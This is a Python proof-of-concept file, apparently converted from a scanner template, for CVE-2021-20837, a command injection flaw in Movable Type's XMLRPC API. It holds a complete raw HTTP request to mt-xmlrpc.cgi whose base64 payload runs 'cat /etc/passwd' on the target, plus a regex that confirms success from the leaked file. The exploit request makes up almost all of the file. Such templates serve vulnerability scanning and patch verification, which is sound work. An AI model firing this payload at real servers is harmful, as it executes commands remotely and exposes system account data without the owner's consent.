# -*- coding: utf-8 -*-
# POC: Movable Type XMLRPC API vulnerable to OS command injection  [severity: high]
# 源文件: 2021-20837.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'CVE-2021-20837',
 'info': {'name': 'Movable Type XMLRPC API vulnerable to OS command injection',
          'author': 'Min Won',
          'description': 'Movable Type 7 r.5002 and earlier (Movable Type 7 Series), Movable Type '
                         '6.8.2 and earlier (Movable Type 6 Series), Movable Type Advanced 7 '
                         'r.5002 and earlier (Movable Type Advanced 7 Series), Movable Type '
                         'Advanced 6.8.2 and earlier (Movable Type Advanced 6 Series), Movable '
                         'Type Premium 1.46 and earlier, and Movable Type Premium Advanced 1.46 '
                         'and earlier allow remote attackers to execute arbitrary OS commands via '
                         'unspecified vectors. Note that all versions of Movable Type 4.0 or later '
                         'including unsupported (End-of-Life, EOL) versions are also affected by '
                         'this vulnerability. Crd --> Orginal Researcher..',
          'reference': 'https://nvd.nist.gov/vuln/detail/CVE-2021-20837',
          'severity': 'high',
          'tags': 'cve,cve2021,rce'},
 'requests': [{'raw': ['POST /cgi-bin/mt/mt-xmlrpc.cgi HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'User-Agent: POC\n'
                       'Accept: */*\n'
                       'Content-Length: 198\n'
                       'Connection: close\n'
                       'Content-Type: text/xml\n'
                       '\n'
                       '<?xml version="1.0" encoding="UTF-8"?>\n'
                       '<methodCall>\n'
                       '<methodName>mt.handler_to_coderef</methodName>\n'
                       '<params>\n'
                       '<param>\n'
                       '<value>\n'
                       '<base64>\n'
                       'YGNhdCAvZXRjL3Bhc3N3ZGA=\n'
                       '</base64>\n'
                       '</value>\n'
                       '</param>\n'
                       '</params>\n'
                       '</methodCall>\n'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex', 'regex': ['root:.*:0:0:'], 'part': 'body'}]}]}
